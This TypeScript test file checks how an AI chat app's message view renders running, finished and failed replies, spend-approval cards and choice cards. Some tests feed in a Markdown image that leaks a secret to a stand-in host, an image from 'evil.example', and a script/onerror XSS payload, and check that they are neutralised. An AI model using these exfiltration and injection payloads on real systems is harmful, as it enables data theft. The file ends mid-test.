// The message view drawn to HTML (react-dom/server), the way a user sees it: a reply at work
// (mascot, live line, elapsed, Stop, a polite live region, the confirm card, the choice card with
// its gallery, swatches and colour pickers), a finished one
// (the collapsed transcript, the answer, artifact cards whose links stay in the app), and the
// replies that did not finish (error, interrupted, stopped). No tiles, tables of tool output or
// reasoning disclosure anywhere. `node components/aichat/__tests__/run.mjs render`.
import assert from "node:assert/strict";
import { describe, it } from "node:test";
import * as React from "react";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";

// jiti compiles JSX to the classic React.createElement; the app's own build uses the automatic runtime.
(globalThis as { React?: typeof React }).React = React;

const { AppRouterContext } = await import("next/dist/shared/lib/app-router-context.shared-runtime");
const { MessageList } = await import("../Messages");
const s = await import("../runState");
type ChatMessage = import("../types").ChatMessage;
type RunView = import("../runState").RunView;

const router = { push: () => {}, replace: () => {}, refresh: () => {}, back: () => {}, forward: () => {}, prefetch: () => {} };

function draw(messages: ChatMessage[], viewOf: (m: ChatMessage) => RunView, activeRunId: string | null = "r1", scope?: string): string {
  return renderToStaticMarkup(
    createElement(
      AppRouterContext.Provider,
      { value: router as never },
      createElement(MessageList, {
        messages,
        avatar: "mascot",
        viewOf,
        activeRunId,
        onStop: () => {},
        onConfirm: () => {},
        onChoose: () => {},
        onRetry: () => {},
        scope,
      }),
    ),
  );
}

const q: ChatMessage = { id: "q", role: "user", content: "Audit kelmio.example and make a client PDF", createdAt: "" };
const a: ChatMessage = { id: "a", role: "assistant", content: "", runId: "r1", createdAt: "" };
const base = { ...s.EMPTY_VIEW };

describe("a reply at work", () => {
  const view: RunView = {
    ...base,
    status: "waiting",
    startedAt: new Date(Date.now() - 75_000).toISOString(),
    liveLine: "Run a site audit of kelmio.example",
    steps: [{ id: "s1", kind: "memory", label: "Recalled 3 things from your Brain", status: "done", startedAt: "" }],
    confirms: [
      {
        confirm: { id: "k1", title: "Run a site audit of kelmio.example", detail: "Crawls up to 500 pages (about 10 DataForSEO credits).", spend: "dataforseo", tool: "audit_start" },
        approved: null,
      },
    ],
  };
  const html = draw([q, a], () => view);

  it("shows the thinking mascot, the line, the time and Stop", () => {
    assert.match(html, /data-state="thinking"/);
    assert.match(html, /Waiting for your answer/);
    assert.match(html, /1 min 1\d s/);
    assert.match(html, /Stop<\/button>/);
    assert.match(html, /aria-live="polite"/);
  });

  it("asks before spending, saying plainly what it costs, with Approve and Skip — and no way to stop asking", () => {
    assert.match(html, /Crawls up to 500 pages \(about 10 DataForSEO credits\)\./);
    assert.match(html, /<span class="font-bold">Costs DataForSEO credits\.<\/span> Billed to your DataForSEO account\. It runs only if you approve\./);
    assert.match(html, />Approve</);
    assert.match(html, />Skip</);
    // Every spend asks, every time: no "Don't ask again", no checkbox, no pointer to a setting.
    assert.doesNotMatch(html, /ask again|type="checkbox"|change it in Settings/i);
    // The card is one labelled group, its cost line the description.
    assert.match(html, /role="group" aria-labelledby="[^"]+" aria-describedby="[^"]+"/);
  });

  it("fills Approve with the app's main button, which has enough contrast in both themes", () => {
    assert.match(html, /class="[^"]*\brn-btn-pri\b[^"]*"[^>]*>Approve</);
    assert.doesNotMatch(html, /bg-primary[^"]*text-white[^"]*"[^>]*>Approve</);
  });

  it("keeps the steps so far behind one collapsed line while it works", () => {
    assert.match(html, /What I&#x27;ve looked at so far \(1\)/);
    assert.match(html, /aria-expanded="false"/);
    assert.doesNotMatch(html, /Recalled 3 things/);
    assert.doesNotMatch(html, /Worked for/);
  });
});

describe("a finished reply", () => {
  const view: RunView = {
    ...base,
    status: "done",
    startedAt: "2026-10-06T10:00:00Z",
    endedAt: "2026-10-06T10:01:12Z",
    narration: "I'll start the audit.",
    answer: "Site Health is **82**. See [the report](/seo/audit/h1) and [the source](https://example.com).",
    steps: [
      { id: "s1", kind: "tool", tool: "audit_start", label: "Site audit of kelmio.example", detail: "500 pages", status: "done", startedAt: "" },
      { id: "s2", kind: "wait", label: "Waited for the audit", status: "done", startedAt: "" },
      { id: "s3", kind: "tool", label: "Client PDF", status: "skipped", startedAt: "" },
    ],
    artifacts: [
      {
        id: "x1",
        kind: "csv",
        title: "Audit issues",
        href: "/api/library/file?name=2026-10%2Fa.csv&id=u1",
        libraryId: "u1",
        librarySeq: 12,
        preview: { headers: ["URL", "Issue"], rows: [["/a", "Missing title"]], rowCount: 240 },
      },
      { id: "x2", kind: "pdf", title: "kelmio.example audit", href: "/api/library/file?name=2026-10%2Fb.pdf", libraryId: "u2", preview: { pages: 9, imageUrl: "/api/library/file?name=2026-10%2Fc.png" } },
      { id: "x3", kind: "flow", title: "Content brief", href: "/flow/12", preview: { excerpt: "Outline…" } },
    ],
  };
  const html = draw([q, { ...a, content: view.answer }], () => view, null);

  it("collapses what it looked at, with the count and the time", () => {
    assert.match(html, /What I looked at \(3\)/);
    assert.match(html, /Worked for 1 min 12 s/);
    assert.match(html, /aria-expanded="false"/);
    // Collapsed: the step lines are not drawn yet.
    assert.doesNotMatch(html, /Waited for the audit/);
  });

  it("draws the answer and a card per deliverable, opening in the app", () => {
    assert.match(html, /Site Health is <strong[^>]*>82<\/strong>/);
    assert.match(html, /240 rows/);
    assert.match(html, /<th[^>]*>URL<\/th>/);
    assert.match(html, /href="\/library\/item\/12"/);
    assert.match(html, /href="\/library\/item\/u2"/);
    assert.match(html, /9 pages/);
    assert.match(html, /href="\/flow\/12"/);
    assert.match(html, /download=1" download=""/);
    // In-app links never open a new window; the outside one does.
    assert.match(html, /href="\/seo\/audit\/h1"(?![^>]*target)/);
    assert.match(html, /href="https:\/\/example.com" target="_blank"/);
    assert.doesNotMatch(html, /href="\/(flow|library|seo)[^"]*"[^>]*target="_blank"/);
  });

  it("has no tool tiles, raw tables of tool output or reasoning disclosure", () => {
    assert.doesNotMatch(html, /Thinking|Thought for|Sources \(/);
    assert.doesNotMatch(html, /data-state="thinking"/);
  });
});

describe("what a model writes that the window would act on by itself", () => {
  const answer = (text: string) => draw([q, { ...a, content: text }], () => ({ ...base, status: "done" as const, answer: text }), null);

  it("never loads another site's image from an answer — it becomes a link the user can see", () => {
    const html = answer("Here: ![chart](http://127.0.0.1:7199/leak?d=BRAIN-SECRET-12345) and ![](https://evil.example/p.png)");
    assert.doesNotMatch(html, /<img[^>]*(127\.0\.0\.1:7199|evil\.example)/);
    assert.match(html, /<a href="http:\/\/127\.0\.0\.1:7199\/leak\?d=BRAIN-SECRET-12345" target="_blank" rel="noopener noreferrer"[^>]*>chart<\/a>/);
    // Its words come last in the link, after the site's saved icon.
    assert.match(html, /<a href="https:\/\/evil\.example\/p\.png" target="_blank" rel="noopener noreferrer"[^>]*>(?:(?!<\/a>).)*Image on evil\.example(?:<\/span>)?<\/a>/);
  });

  it("still shows the app's own pictures", () => {
    assert.match(answer("![cover](/api/library/file?name=2026-10%2Fc.png)"), /<img[^>]*src="\/api\/library\/file\?name=2026-10%2Fc\.png"/);
  });

  it("does not put a link inside a link ([https://x](https://x))", () => {
    const html = answer("See [https://kelmio.example/a?b=c](https://kelmio.example/a?b=c).");
    assert.equal(html.match(/<a /g)?.length, 1);
    assert.doesNotMatch(html, /<a [^>]*>[^<]*<a /);
  });

  it("wraps a long unbroken string inside the answer instead of running past it", () => {
    assert.match(answer("x".repeat(120)), /\[overflow-wrap:anywhere\]/);
  });
});

describe("deliverables and saves", () => {
  const view: RunView = {
    ...base,
    status: "done",
    answer: "Done.",
    steps: [{ id: "m1", kind: "tool", tool: "brain_remember", label: "Remember", detail: "Saved to kelmio.example's Brain", status: "done", startedAt: "" }],
    artifacts: [{ id: "z1", kind: "zip", title: "Audit CSV pack", href: "/library/item/31", libraryId: "u9", librarySeq: 31 }],
  };

  it("opens a deliverable in the chat's own property's Library", () => {
    const html = draw([q, { ...a, content: "Done." }], () => view, null, "kelmio.example");
    assert.match(html, /href="\/library\/item\/31\?siteUrl=kelmio\.example"/);
    // Without a scope (General, or a test) the plain item page, as before.
    assert.match(draw([q, { ...a, content: "Done." }], () => view, null), /href="\/library\/item\/31"/);
  });

  it("shows every Brain save under the answer, with the way to the Brain", () => {
    const html = draw([q, { ...a, content: "Done." }], () => view, null);
    assert.match(html, /Saved to kelmio\.example&#x27;s Brain/);
    assert.match(html, /href="\/brain"[^>]*>Open Brain</);
  });

  it("a LinkedIn PDF that could not be printed here offers a fresh print view, never a one-time link", () => {
    const printed: RunView = {
      ...view,
      steps: [],
      artifacts: [
        {
          id: "carousel-pdf:c1",
          kind: "pdf",
          title: "5 onboarding fixes — LinkedIn PDF (print view)",
          href: "/ai/carousels/c1",
          printCarouselId: "c1",
          preview: { pages: 6, imageUrl: "/api/carousels/img?name=0.png" },
        },
      ],
    };
    const html = draw([q, { ...a, content: "Done." }], () => printed, null, "kelmio.example");
    assert.match(html, /<button type="button"[^>]*>.*?Print view<\/button>/, "a button that asks for a fresh link on click");
    assert.match(html, /href="\/ai\/carousels\/c1"[^>]*>Open</, "Open goes to the carousel's page, where LinkedIn PDF is");
    assert.doesNotMatch(html, /\/api\/reports\/render|Download/, "no stale link, nothing to download yet");
    // Any other PDF card has no print view.
    assert.doesNotMatch(draw([q, { ...a, content: "Done." }], () => view, null), /Print view/);
  });
});

describe("replies that did not finish", () => {
  const msgs: ChatMessage[] = [q, { ...a, runId: "old" }];
  it("says what went wrong in plain words with Try again", () => {
    const html = draw(msgs, () => ({ ...base, status: "error", error: { code: "x", message: "TypeError: x at y.js:1:2" } }));
    assert.match(html, /role="alert"/);
    assert.match(html, /Something went wrong and the reply stopped\./);
    assert.match(html, /Try again/);
    assert.match(html, /data-state="error"/);
  });

  it("says the app was closed, with Run again", () => {
    const html = draw(msgs, () => ({ ...base, status: "interrupted" }));
    assert.match(html, /The app was closed while I was working on this/);
    assert.match(html, /Run again/);
  });

  it("says it was stopped", () => {
    assert.match(draw(msgs, () => ({ ...base, status: "cancelled", answer: "Half" })), /You stopped this reply\./);
  });

  it("offers Stop only for the run this window follows", () => {
    const working = { ...base, status: "running" as const, liveLine: "Working…" };
    assert.doesNotMatch(draw(msgs, () => working, "another"), /Stop<\/button>/);
    assert.match(draw(msgs, () => working, "old"), /Stop<\/button>/);
  });
});

describe("the spend card on its own (AI chat, the Dock and X Master's chat share it)", async () => {
  const { ConfirmCard } = await import("../ConfirmCard");
  const xAsk = { id: "k9", title: "Search X for “ai seo”", detail: "One Test X data search: one page of posts, about $0.003.", spend: "x" as const, tool: "x_search" };
  const card = (props: Record<string, unknown>) => renderToStaticMarkup(createElement(ConfirmCard, { confirm: xAsk, onAnswer: () => {}, ...props }));

  it("is a waiting card the chat brings into view when it arrives (../cardScroll)", () => {
    assert.match(card({}), /role="group"[^>]*data-waiting-card="k9"/);
  });

  it("names what an X search costs and whose key pays", () => {
    const html = card({});
    assert.match(html, /Search X for “ai seo”/);
    assert.match(html, /Costs X data credits\.<\/span> Billed to your account with the X data provider\. It runs only if you approve\./);
    assert.doesNotMatch(html, /disabled=""/);
  });

  it("while the answer is on its way: both buttons off and a polite 'Sending' line", () => {
    const html = card({ busy: true });
    assert.equal((html.match(/<button[^>]*disabled=""/g) ?? []).length, 2);
    assert.match(html, /role="status"[^>]*>.*Sending your answer…/);
    assert.match(html, /motion-reduce:animate-none/);
  });

  it("when it did not arrive: says so as an alert, and the buttons work again", () => {
    const html = card({ error: "Your answer didn't reach AI chat." });
    assert.match(html, /role="alert"[^>]*>Your answer didn&#x27;t reach AI chat\.</);
    assert.doesNotMatch(html, /disabled=""/);
  });
});

describe("the choice card (a tool asks the user to choose before it goes on)", async () => {
  const { ChoiceCard } = await import("../ChoiceCard");
  type RunChoice = import("@/lib/ai/agent/protocol").RunChoice;
  const covers = (n: number) => Array.from({ length: n }, (_, i) => ({ id: `t${i}`, label: `Template ${i}`, imageUrl: `/carousel-refs/t${i}/cover.jpg` }));
  const choice = (over: Partial<RunChoice> = {}): RunChoice => ({
    id: "ch_1",
    tool: "create_carousel",
    title: "Set up your carousel",
    detail: "Pick a template, a brand and its colours.",
    fields: [
      { key: "template", label: "Template", kind: "gallery", default: "t1", options: covers(3) },
      {
        key: "brand",
        label: "Brand",
        kind: "brand",
        default: "kelmio",
        options: [
          { id: "kelmio", label: "kelmio.example", detail: "Plain-spoken SEO tips", colors: ["#14532d", "#22c55e"], imageUrl: "/api/reports/brand/logo?site=kelmio.example" },
          { id: "none", label: "No brand" },
        ],
      },
      {
        key: "colors",
        label: "Colours",
        kind: "palette",
        allowCustom: true,
        hint: "Used for the backgrounds and the headings.",
        default: "brand",
        options: [
          { id: "brand", label: "The brand's colours", colorsFrom: "brand" },
          { id: "mono", label: "Black and white", colors: ["#111111", "#ffffff"] },
        ],
      },
      { key: "tone", label: "Tone", kind: "single", default: "plain", options: [{ id: "plain", label: "Plain" }, { id: "bold", label: "Bold", detail: "Short and loud" }] },
    ],
    ...over,
  });
  const card = (props: Record<string, unknown> = {}) =>
    renderToStaticMarkup(createElement(ChoiceCard, { choice: choice(), onSubmit: () => {}, onCancel: () => {}, ...props }));
  /** The <tag …> elements whose attributes include every one given (React orders attributes its own way). */
  const tagsWith = (html: string, tag: string, ...attrs: string[]) =>
    (html.match(new RegExp(`<${tag}\\b[^>]*>`, "g")) ?? []).filter((t) => attrs.every((a) => t.includes(a)));
  const attr = (tag: string, name: string) => tag.match(new RegExp(` ${name}="([^"]*)"`))?.[1];

  it("is one labelled group: the title, what it is for, a fieldset per field, Continue and Cancel", () => {
    const html = card();
    assert.match(html, /role="group" aria-labelledby="[^"]+" aria-describedby="[^"]+"/);
    assert.match(html, /Set up your carousel/);
    assert.match(html, /Pick a template, a brand and its colours\./);
    assert.deepEqual([...html.matchAll(/<legend[^>]*>([^<]+)<\/legend>/g)].map((m) => m[1]), ["Template", "Brand", "Colours", "Tone"]);
    assert.match(html, /Used for the backgrounds and the headings\./);
    assert.match(html, /<button type="submit"[^>]*\brn-btn-pri\b[^>]*>Continue<\/button>/);
    assert.match(html, /<button type="button"[^>]*>Cancel<\/button>/);
    assert.doesNotMatch(html, /disabled=""/);
  });

  it("shows the gallery as cover tiles, the default picked with a check, every pick a native radio", () => {
    const html = card();
    assert.equal((html.match(/src="\/carousel-refs\/t\d\/cover\.jpg"/g) ?? []).length, 3);
    assert.match(html, /aspect-ratio:4 \/ 5/);
    // Radios share a name per field, so arrow keys move the pick; the default is the checked one.
    const radios = tagsWith(html, "input", 'type="radio"').filter((t) => /value="t\d"/.test(t));
    assert.equal(radios.length, 3);
    assert.equal(new Set(radios.map((t) => attr(t, "name"))).size, 1);
    assert.deepEqual(radios.filter((t) => t.includes('checked=""')).map((t) => attr(t, "value")), ["t1"]);
    assert.equal((html.match(/lucide-check\b/g) ?? []).length, 1);
    assert.match(html, /peer-focus-visible:outline-2/);
    // Three of them: no search box and nothing hidden.
    assert.doesNotMatch(html, /type="search"/);
    assert.doesNotMatch(html, /Show all/);
  });

  it("follows the brand live: 'the brand's colours' shows the picked brand's swatch", () => {
    const html = card();
    const row = html.slice(html.indexOf("The brand&#x27;s colours") - 600, html.indexOf("The brand&#x27;s colours"));
    assert.match(row, /background-color:#14532d/);
    assert.match(row, /background-color:#22c55e/);
    // With "No brand" picked it has none to show, and says so with an empty chip instead.
    const plain = renderToStaticMarkup(
      createElement(ChoiceCard, {
        choice: choice({ fields: choice().fields.map((f) => (f.key === "brand" ? { ...f, default: "none" } : f)) }),
        onSubmit: () => {},
        onCancel: () => {},
      }),
    );
    const plainRow = plain.slice(plain.indexOf("The brand&#x27;s colours") - 600, plain.indexOf("The brand&#x27;s colours"));
    assert.doesNotMatch(plainRow, /background-color:#14532d/);
    assert.match(plainRow, /border-dashed/);
  });

  it("lists brands with their swatch, logo, name and one line; custom colours as up to five pickers", () => {
    const html = card();
    assert.match(html, /<img src="\/api\/reports\/brand\/logo\?site=kelmio\.example" alt=""/);
    assert.match(html, /Plain-spoken SEO tips/);
    assert.match(html, /Custom colours/);
    assert.doesNotMatch(html, /type="color"/, "the pickers open with the Custom option");
    const custom = renderToStaticMarkup(
      createElement(ChoiceCard, {
        choice: choice({ fields: choice().fields.map((f) => (f.key === "colors" ? { ...f, default: "custom:#111111,#ff3b30" } : f)) }),
        onSubmit: () => {},
        onCancel: () => {},
      }),
    );
    assert.equal(tagsWith(custom, "input", 'type="color"').length, 2);
    assert.equal(tagsWith(custom, "input", 'type="color"', 'value="#111111"', 'aria-label="Colour 1"').length, 1);
    assert.equal(tagsWith(custom, "input", 'type="color"', 'value="#ff3b30"', 'aria-label="Colour 2"').length, 1);
    assert.equal(tagsWith(custom, "button", 'aria-label="Remove colour 2"').length, 1);
    assert.match(custom, /Add colour/);
    // Five is the most: no "Add colour" then, and a single colour cannot be removed.
    const five = renderToStaticMarkup(
      createElement(ChoiceCard, {
        choice: choice({ fields: choice().fields.map((f) => (f.key === "colors" ? { ...f, default: "custom:#111111,#222222,#333333,#444444,#555555" } : f)) }),
        onSubmit: () => {},
        onCancel: () => {},
      }),
    );
    assert.doesNotMatch(five, /Add colour/);
    const one = renderToStaticMarkup(
      createElement(ChoiceCard, {
        choice: choice({ fields: choice().fields.map((f) => (f.key === "colors" ? { ...f, default: "custom:#111111" } : f)) }),
        onSubmit: () => {},
        onCancel: () => {},
      }),
    );
    assert.equal(tagsWith(one, "button", 'aria-label="Remove colour 1"', 'disabled=""').length, 1);
  });

  it("a long gallery gets a search box and shows the first few with 'Show all'; the Dock's shows fewer", () => {
    const many = choice({ fields: [{ key: "template", label: "Template", kind: "gallery", default: "t20", options: covers(48) }] });
    const html = renderToStaticMarkup(createElement(ChoiceCard, { choice: many, onSubmit: () => {}, onCancel: () => {} }));
    assert.equal(tagsWith(html, "input", 'type="search"', 'placeholder="Search template…"', 'aria-label="Search template"').length, 1);
    assert.match(html, /Show all 48/);
    // Two rows of small tiles (ten), plus the pick, which stays on screen though it sits further down.
    assert.equal(tagsWith(html, "input", 'type="radio"').length, 11);
    assert.equal(tagsWith(html, "input", 'type="radio"', 'value="t20"', 'checked=""').length, 1);
    assert.match(html, /minmax\(5\.5rem,1fr\)/, "small tiles in AI chat too");
    const dock = renderToStaticMarkup(createElement(ChoiceCard, { choice: many, compact: true, onSubmit: () => {}, onCancel: () => {} }));
    assert.equal(tagsWith(dock, "input", 'type="radio"').length, 7);
    assert.match(dock, /minmax\(5\.5rem,1fr\)/);
  });

  it("'No template' is a tile of its own — 'Style default' — not the broken-picture fallback", () => {
    const withNone = choice({
      fields: [{ key: "template", label: "Template", kind: "gallery", default: "none", options: [{ id: "none", label: "No template (style default)" }, ...covers(2)] }],
    });
    const html = renderToStaticMarkup(createElement(ChoiceCard, { choice: withNone, onSubmit: () => {}, onCancel: () => {} }));
    const none = html.slice(html.indexOf('value="none"'), html.indexOf('value="t0"'));
    assert.match(none, /lucide-square-dashed/);
    assert.match(none, />Style default</);
    assert.doesNotMatch(none, /lucide-image-off/, "the preselected tile does not look like a failed picture");
    assert.equal(tagsWith(html, "input", 'type="radio"', 'value="none"', 'checked=""').length, 1);
    assert.match(none, />No template \(style default\)</);
  });

  it("a short single choice (a size, a slide count) is a row of chips — still one native radio group", async () => {
    const sized = choice({
      fields: [
        { key: "size", label: "Size", kind: "single", default: "4:5", options: [{ id: "4:5", label: "4:5 portrait" }, { id: "1:1", label: "1:1 square" }, { id: "9:16", label: "9:16 story" }] },
        { key: "slides", label: "Slides", kind: "single", default: "6", options: [5, 6, 8, 10].map((n) => ({ id: String(n), label: `${n} slides` })) },
      ],
    });
    const html = renderToStaticMarkup(createElement(ChoiceCard, { choice: sized, onSubmit: () => {}, onCancel: () => {} }));
    const size = tagsWith(html, "input", 'type="radio"').filter((t) => /value="(4:5|1:1|9:16)"/.test(t));
    assert.equal(size.length, 3);
    assert.equal(new Set(size.map((t) => attr(t, "name"))).size, 1, "one group: arrow keys move the pick");
    assert.ok(size.every((t) => t.includes("sr-only")), "the chip is the label; the radio stays for the keyboard and screen readers");
    assert.deepEqual(size.filter((t) => t.includes('checked=""')).map((t) => attr(t, "value")), ["4:5"]);
    assert.match(html, /peer-focus-visible:outline-2[^"]*"[^>]*>(?:<svg[^>]*>.*?<\/svg>)?4:5 portrait</, "the focus ring is on the chip");
    assert.equal((html.match(/rounded-md border px-2\.5 py-1 text-xs/g) ?? []).length, 7, "seven chips, no rows");
    // An option with a line under it keeps the list: the Tone field and the approval's Next.
    const listed = card();
    assert.doesNotMatch(listed.slice(listed.indexOf(">Tone<")), /rounded-md border px-2\.5 py-1 text-xs/);
    const { chipField } = await import("../ChoiceCard");
    assert.equal(chipField(sized.fields[0]), true);
    assert.equal(chipField(choice().fields[3]), false, "an option with a detail line");
    assert.equal(chipField(choice().fields[1]), false, "not a single field");
  });

  it("is a waiting card the chat can bring into view, with its buttons kept in reach at the bottom", () => {
    const html = card();
    assert.equal(tagsWith(html, "div", 'role="group"', 'data-waiting-card="ch_1"').length, 1);
    const row = html.slice(html.lastIndexOf("sticky bottom-"), html.indexOf(">Continue<"));
    assert.match(row, />Cancel</, "both buttons are in the row that stays in view");
    assert.match(html, /sticky bottom-\[calc\(var\(--chat-pad-b,0px\)\*-1\)\][^"]*bg-sunk/, "its own background, over the chat's padding too");
    // Rows two to a line on AI chat's card, one in the Dock's.
    assert.match(html, /grid gap-1\.5 sm:grid-cols-2/);
    assert.doesNotMatch(card({ compact: true }), /sm:grid-cols-2/);
  });

  it("Enter on a radio picks it and never sends; Enter or Escape in the search box stays there", async () => {
    const { formKeys, searchKeys } = await import("../ChoiceCard");
    const press = (key: string, target: Record<string, unknown>, mods: { metaKey?: boolean; ctrlKey?: boolean } = {}) => {
      const e = { key, target, metaKey: false, ctrlKey: false, ...mods, prevented: false, preventDefault() { this.prevented = true; } };
      formKeys(e as never);
      return e.prevented;
    };
    let clicked = 0;
    const radio = (checked: boolean, disabled = false) => ({ tagName: "INPUT", type: "radio", checked, disabled, click: () => clicked++ });
    assert.equal(press("Enter", radio(false)), true, "Enter on a radio is not a submit");
    assert.equal(clicked, 1, "it picks the radio");
    assert.equal(press("Enter", radio(true)), true);
    assert.equal(clicked, 1, "already picked: nothing to do");
    assert.equal(press("Enter", radio(false, true)), true);
    assert.equal(clicked, 1, "a disabled one is not picked");
    assert.equal(press("Enter", { tagName: "INPUT", type: "checkbox", checked: false, click: () => clicked++ }), true);
    assert.equal(press(" ", radio(false)), false, "Space keeps the browser's own meaning");
    assert.equal(press("Enter", { tagName: "BUTTON", type: "submit" }), false, "the button still sends");
    assert.equal(press("Enter", { tagName: "TEXTAREA" }), false, "a text box handles its own keys");
    let cleared = 0;
    const key = (k: string) => {
      const e = { key: k, prevented: false, preventDefault() { this.prevented = true; } };
      searchKeys(e as never, () => cleared++);
      return e.prevented;
    };
    assert.equal(key("Enter"), true, "Enter in the search box is not Continue");
    assert.equal(cleared, 0);
    assert.equal(key("Escape"), true, "Escape stays in the card: the Dock closes on an Escape nobody took");
    assert.equal(cleared, 1, "and clears the search");
    assert.equal(key("a"), false);
  });

  it("never loads a picture from another site, and a tile without one still reads", () => {
    const odd = choice({
      fields: [
        {
          key: "template",
          label: "Template",
          kind: "gallery",
          default: "a",
          options: [
            { id: "a", label: "Outside", imageUrl: "https://evil.example/a.png" },
            { id: "b", label: "Protocol-relative", imageUrl: "//evil.example/b.png" },
            { id: "c", label: "No cover" },
          ],
        },
      ],
    });
    const html = renderToStaticMarkup(createElement(ChoiceCard, { choice: odd, onSubmit: () => {}, onCancel: () => {} }));
    assert.doesNotMatch(html, /<img/);
    assert.equal((html.match(/lucide-image-off/g) ?? []).length, 3);
    assert.match(html, />Outside</);
  });

  it("while the answer is on its way every control is off; when it failed, says so and works again", () => {
    const busy = card({ busy: true });
    assert.match(busy, /role="status"[^>]*>.*Sending your choice…/);
    assert.equal(tagsWith(busy, "button", 'type="submit"', 'disabled=""').length, 1);
    assert.match(busy, /disabled=""[^>]*>Cancel</);
    const radios = tagsWith(busy, "input", 'type="radio"');
    assert.ok(radios.length > 0 && radios.every((t) => t.includes('disabled=""')), "no radio left on");
    const failed = card({ error: "That choice isn't one of the options shown. Pick again." });
    assert.match(failed, /role="alert"[^>]*>That choice isn&#x27;t one of the options shown\. Pick again\.</);
    assert.doesNotMatch(failed, /disabled=""/);
  });

  it("sits in the reply at work, which waits for the user's choice; a settled one is a transcript line", () => {
    const pending: RunView = {
      ...base,
      status: "waiting",
      startedAt: new Date(Date.now() - 5_000).toISOString(),
      liveLine: "Waiting for your choice: Set up your carousel",
      choices: [{ choice: choice(), values: null, settled: false }],
    };
    const html = draw([q, a], () => pending);
    assert.match(html, /Waiting for your choice</);
    assert.match(html, /aria-live="polite">Waiting for your choice: Set up your carousel</);
    assert.match(html, />Continue</);
    // The Dock draws the compact one.
    assert.match(
      renderToStaticMarkup(
        createElement(AppRouterContext.Provider, { value: router as never }, createElement(MessageList, {
          messages: [q, a], avatar: "mascot", viewOf: () => pending, activeRunId: "r1",
          onStop: () => {}, onConfirm: () => {}, onChoose: () => {}, onRetry: () => {}, compact: true,
        })),
      ),
      /minmax\(5\.5rem,1fr\)/,
    );
    const settled: RunView = { ...base, status: "done", answer: "Made it.", choices: [{ choice: choice(), values: { template: "t2", brand: "none", colors: "mono", tone: "plain" }, settled: true }] };
    const done = draw([q, { ...a, content: "Made it." }], () => settled, null);
    assert.doesNotMatch(done, />Continue</, "an answered card can't be answered twice");
    assert.match(done, /What I looked at \(0\)/);
  });
});

describe("the approval card (a document to approve before the next step)", async () => {
  const { ChoiceCard, PreviewPane, submitLabelOf } = await import("../ChoiceCard");
  const { WaitingElsewhereNotice } = await import("../Messages");
  type RunChoice = import("@/lib/ai/agent/protocol").RunChoice;
  const doc = "# Local SEO for dentists\n\n## Why it matters\n\n- Maps pack\n- Reviews";
  const approval = (over: Partial<RunChoice> = {}, decision = "approve"): RunChoice => ({
    id: "ch_ap",
    tool: "write_content",
    title: "Approve the outline",
    detail: "Writing it uses your AI model.",
    preview: { title: "Outline: Local SEO for dentists", markdown: doc, href: "/flow/12" },
    submitLabel: "Approve & write",
    spend: "ai",
    fields: [
      { key: "edited", label: "Edit", kind: "text", options: [], default: doc, multiline: true, maxLength: 20_000, editsPreview: true },
      {
        key: "decision",
        label: "Next",
        kind: "single",
        default: decision,
        options: [
          { id: "approve", label: "Approve & write", submitLabel: "Approve & write" },
          { id: "revise", label: "Ask for changes", submitLabel: "Revise" },
        ],
      },
      {
        key: "notes",
        label: "What should change?",
        kind: "text",
        options: [],
        default: "",
        multiline: true,
        maxLength: 2000,
        placeholder: "Shorter intro, add a section on pricing…",
        showWhen: { field: "decision", equals: "revise" },
      },
    ],
    ...over,
  });
  const inRouter = (el: ReturnType<typeof createElement>) => renderToStaticMarkup(createElement(AppRouterContext.Provider, { value: router as never }, el));
  const card = (choice: RunChoice, props: Record<string, unknown> = {}) =>
    inRouter(createElement(ChoiceCard, { choice, onSubmit: () => {}, onCancel: () => {}, ...props }));
  const tagsWith = (html: string, tag: string, ...attrs: string[]) =>
    (html.match(new RegExp(`<${tag}\\b[^>]*>`, "g")) ?? []).filter((t) => attrs.every((a) => t.includes(a)));

  it("shows the document first, rendered (no raw HTML), in its own scrolling pane, with Open full draft", () => {
    const html = card(approval({ preview: { title: "Outline", markdown: `${doc}\n\n<script>alert(1)</script><img src=x onerror=alert(1)>`, href: "/flow/12" } }));
    const pane = tagsWith(html, "div", 'role="region"', 'aria-label="Outline"');
    assert.equal(pane.length, 1);
    assert.match(pane[0], /max-h-\[50vh\]/);
    assert.match(pane[0], /overflow-y-auto/);
    assert.match(pane[0], /tabindex="0"/, "the keyboard can scroll it");
    assert.match(html, /Local SEO for dentists/);
    assert.match(html, /Why it matters/);
    assert.doesNotMatch(html, /<script>|<img src="x"/, "Markdown, never the model's HTML");
    assert.equal(tagsWith(html, "a", 'href="/flow/12"').length, 1);
    assert.match(html, /> Open full draft<\/a>/);
    // The pane comes before the fields.
    assert.ok(html.indexOf('role="region"') < html.indexOf("<fieldset"));
    // The Dock's is shorter; a link to another site is never drawn.
    assert.match(card(approval(), { compact: true }), /max-h-\[32vh\]/);
    assert.doesNotMatch(card(approval({ preview: { markdown: doc, href: "https://evil.example/draft" } })), /Open full draft/);
  });

  it("an editable preview has an Edit toggle; the editor itself is not a separate field", () => {
    const html = card(approval());
    const toggle = tagsWith(html, "button", 'aria-pressed="false"');
    assert.equal(toggle.length, 1);
    assert.match(html, /aria-pressed="false"[^>]*>.*Edit<\/button>/);
    assert.doesNotMatch(html, />Edit<\/label>|font-mono/, "no editor until Edit is pressed");
    // Without an editable field: no toggle.
    const plain = card(approval({ fields: approval().fields.slice(1) }));
    assert.equal(tagsWith(plain, "button", "aria-pressed").length, 0);
  });

  it("editing: the Markdown in a monospace box with its count and Reset; back to the rendered view with the edits", () => {
    const field = approval().fields[0];
    const pane = (text: string, editing: boolean) =>
      inRouter(createElement(PreviewPane, { preview: approval().preview!, editor: field, text, editing, onEditing: () => {}, onText: () => {} }));
    const same = pane(doc, true);
    const box = tagsWith(same, "textarea");
    assert.equal(box.length, 1);
    assert.match(box[0], /font-mono/);
    assert.match(box[0], /maxLength="20000"/);
    assert.match(same, /<textarea[^>]*># Local SEO for dentists/);
    assert.match(same, /aria-pressed="true"[^>]*>.*Preview<\/button>/);
    assert.match(same, new RegExp(`${doc.length} / 20,000 characters`));
    assert.equal(tagsWith(same, "button", 'disabled=""').filter((t) => !t.includes("aria-pressed")).length, 1, "Reset is off while nothing changed");
    assert.match(same, /class="sr-only"[^>]*>Edit Outline: Local SEO for dentists \(Markdown\)</);
    const changed = pane(`${doc}\n- Opening hours`, true);
    assert.equal(tagsWith(changed, "button", 'disabled=""').length, 0, "Reset works once there is something to undo");
    // Approve with the box emptied: refused, and said under the box (the original is never sent as approved).
    const empty = inRouter(
